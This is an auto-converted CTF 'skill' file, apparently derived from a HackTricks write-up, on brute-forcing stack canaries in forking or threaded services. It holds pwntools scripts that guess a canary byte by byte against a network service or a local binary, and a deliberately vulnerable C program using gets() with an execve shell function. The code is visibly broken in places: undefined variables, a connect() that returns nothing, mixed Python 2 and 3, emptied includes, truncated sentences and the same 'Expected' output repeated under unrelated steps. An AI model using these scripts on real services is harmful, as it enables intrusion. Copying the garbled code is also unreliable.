---
id: challenge-bf-forked-threaded-stack-canaries-990d05
name: BF Forked & Threaded Stack Canaries
description: The best way to bypass a simple canary is if the binary is a program forking child processes every time you establish a new connection with it (network service), because every time you connect to it the same canary will be used. Then, the best way to bypass the canary is just to brute-force it char by char, and you can figure out if the guessed canary byte was correct checking if the program has crashed or continues its regular flow. In this example the function brute-forces an 8 Bytes canary (x64) and distinguish between a correct guessed byte and a bad byte just checking if a response is sen
category: pwn
triggers: [bf forked threaded stack canaries, rop, unknown, forked, threaded, stack, canaries]
tools: [python, pwntools, gdb, checksec]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-8152771ab5c5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# BF Forked & Threaded Stack Canaries

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-8152771ab5c5.json` (`TECH-18A4A8EEA4BFDC14`)
**Source validation:** `imported`

## When to use

- BF Forked & Threaded Stack Canaries
- rop
- Unknown

## Steps

### 1. Example 1

This example is implemented for 64bits but could be easily implemented for 32 bits.

```python
from pwn import *

def connect():
    r = remote("localhost", 8788)

def get_bf(base):
    canary = ""
    guess = 0x0
    base += canary

    while len(canary) < 8:
        while guess != 0xff:
            r = connect()

            r.recvuntil("Username: ")
            r.send(base + chr(guess))

            if "SOME OUTPUT" in r.clean():
                print "Guessed correct byte:", format(guess, '02x')
                canary += chr(guess)
                base += chr(guess)
                guess = 0x0
                r.close()
                break
            else:
                guess += 1
                r.close()

    print "FOUND:\\x" + '\\x'.join("{:02x}".format(ord(c)) for c in canary)
    return base
    
canary_offset = 1176
base = "A" * canary_offset
print("Brute-Forcing canary")
base_canary = get_bf(base) #Get yunk data + canary
CANARY = u64(base_can[len(base_canary)-8:]) #Get the canary
```

### 2. Example 2

This is implemented for 32 bits, but this could be easily changed to 64bits.\ Also note that for this example the program expected first a byte to indicate the size of the input and the payload.

```python
from pwn import *

# Here is the function to brute force the canary
def breakCanary():
	known_canary = b""
	test_canary = 0x0
	len_bytes_to_read = 0x21
	
	for j in range(0, 4):
		# Iterate up to 0xff times to brute force all posible values for byte
		for test_canary in range(0xff):
			print(f"\rTrying canary: {known_canary} {test_canary.to_bytes(1, 'little')}", end="")
			
			# Send the current input size
			target.send(len_bytes_to_read.to_bytes(1, "little"))

			# Send this iterations canary
			target.send(b"0"*0x20 + known_canary + test_canary.to_bytes(1, "little"))

			# Scan in the output, determine if we have a correct value
			output = target.recvuntil(b"exit.")
			if b"YUM" in output:
				# If we have a correct value, record the canary value, reset the canary value, and move on
				print(" - next byte is: " + hex(test_canary))
				known_canary = known_canary + test_canary.to_bytes(1, "little")
				len_bytes_to_read += 1
				break

	# Return the canary
	return known_canary

# Start the target process
target = process('./feedme')
#gdb.attach(target)

# Brute force the canary
canary = breakCanary()
log.info(f"The canary is: {canary}")
```

### 3. Example

The following program is vulnerable to Buffer Overflow, but it is compiled with canary: Notice that vuln is called inside a thread. In GDB we can take a look at vuln, specifically, at the point where the program calls gets to read input data: The above represents the address of data, where the program will write user input. The stack canary is found at 0x7ffff7d7ee48 (0x493fdc653a156800), and the return address is at 0x7ffff7d7ee50 (0x00007ffff7e17ac3): Notice that the stack addresses do not bel

```bash
#include 
#include 
#include 
#include 

// gcc thread_canary.c -no-pie -l pthread -o thread_canary

void win() {
    execve("/bin/sh", NULL, NULL);
}

void* vuln() {
    char data[0x20];
    gets(data);
}

int main() {
    pthread_t thread;

    pthread_create(&thread, NULL, vuln, NULL);
    pthread_join(thread, NULL);

    return 0;
}
```

**Expected:** gef> vmmap stack [ Legend: Code | Heap | Stack | Writable | ReadOnly | None | RWX ] Start End Size Offset Perm Path 0x00007ffff7580000 0x00007ffff7d83000 0x0000000000803000 0x0000000000000000 rw- <- $rbx, $rsp, $rbp, $rsi, $rdi, $r12 0x00007ffffffde000 0x00007ffffffff000 0x0000000000021000 0x0000000000000000 rw- [stack] <- $r9, $r15

### 4. Example (command 2)

The following program is vulnerable to Buffer Overflow, but it is compiled with canary: Notice that vuln is called inside a thread. In GDB we can take a look at vuln, specifically, at the point where the program calls gets to read input data: The above represents the address of data, where the program will write user input. The stack canary is found at 0x7ffff7d7ee48 (0x493fdc653a156800), and the return address is at 0x7ffff7d7ee50 (0x00007ffff7e17ac3): Notice that the stack addresses do not bel

```bash
gef> break gets
Breakpoint 1 at 0x4010a0
gef> run
...
gef> x/10gx $rdi
0x7ffff7d7ee20: 0x0000000000000000      0x0000000000000000
0x7ffff7d7ee30: 0x0000000000000000      0x0000000000000000
0x7ffff7d7ee40: 0x0000000000000000      0x493fdc653a156800
0x7ffff7d7ee50: 0x0000000000000000      0x00007ffff7e17ac3
0x7ffff7d7ee60: 0x0000000000000000      0x00007ffff7d7f640
```

**Expected:** gef> vmmap stack [ Legend: Code | Heap | Stack | Writable | ReadOnly | None | RWX ] Start End Size Offset Perm Path 0x00007ffff7580000 0x00007ffff7d83000 0x0000000000803000 0x0000000000000000 rw- <- $rbx, $rsp, $rbp, $rsi, $rdi, $r12 0x00007ffffffde000 0x00007ffffffff000 0x0000000000021000 0x0000000000000000 rw- [stack] <- $r9, $r15

### 5. Example (command 3)

The following program is vulnerable to Buffer Overflow, but it is compiled with canary: Notice that vuln is called inside a thread. In GDB we can take a look at vuln, specifically, at the point where the program calls gets to read input data: The above represents the address of data, where the program will write user input. The stack canary is found at 0x7ffff7d7ee48 (0x493fdc653a156800), and the return address is at 0x7ffff7d7ee50 (0x00007ffff7e17ac3): Notice that the stack addresses do not bel

```bash
gef> telescope $rdi 8 -n
0x7ffff7d7ee20|+0x0000|+000: 0x0000000000000000    ->  0xe8ff31fffffe6fe9  <-  retaddr[2]
```

**Expected:** gef> vmmap stack [ Legend: Code | Heap | Stack | Writable | ReadOnly | None | RWX ] Start End Size Offset Perm Path 0x00007ffff7580000 0x00007ffff7d83000 0x0000000000803000 0x0000000000000000 rw- <- $rbx, $rsp, $rbp, $rsi, $rdi, $r12 0x00007ffffffde000 0x00007ffffffff000 0x0000000000021000 0x0000000000000000 rw- [stack] <- $r9, $r15

## Placeholders to review

`SOME`, `OUTPUT`, `FOUND`, `CANARY`, `YUM`, `NULL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
